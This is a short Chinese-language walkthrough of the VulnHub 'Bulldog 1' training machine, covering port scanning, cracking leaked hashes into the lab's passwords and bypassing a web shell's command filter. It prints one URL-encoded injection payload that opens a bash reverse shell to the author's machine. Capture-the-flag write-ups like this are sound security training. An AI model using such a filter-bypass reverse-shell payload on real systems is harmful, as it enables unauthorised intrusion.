---
title: "VulnHub · Bulldog 1"
published: 2024-10-11T13:56:00.000+00:00
description: "开机改网卡 8080和80端口一样的 发现隐藏信息，疑似账号密码： hashcat跑半天，破解hash还是建议使用在线的： 破解出的密码如下： bulldog sarah@bulldogindustries.com bulldoglover"
category: "VulnHub"
tags: ["Linux", "Bypass"]
draft: false
lang: zh_CN
---
开机改网卡

## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

## WEB渗透

8080和80端口一样的

![](./img-03.webp)

发现隐藏信息，疑似账号密码：

![](./img-04.webp)

hashcat跑半天，破解hash还是建议使用在线的：

![](./img-05.webp)

破解出的密码如下：

[nick@bulldogindustries.com](http://nick@bulldogindustries.com)

bulldog

sarah@bulldogindustries.com

bulldoglover

登录后，成功进去webhell

![](./img-06.webp)

阻止危险shell，那我想的就是绕过了：

![](./img-07.webp)

记得url编码：

ls|%62%61%73%68%20%2d%63%20%27%2f%62%69%6e%2f%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%30%2e%31%30%2e%31%30%2e%31%32%38%2f%38%38%38%38%20%30%3e%26%31%27

![](./img-08.webp)

## 提权

![](./img-09.webp)

没什么好说的，前面靶场遇到过的：

![](./img-10.webp)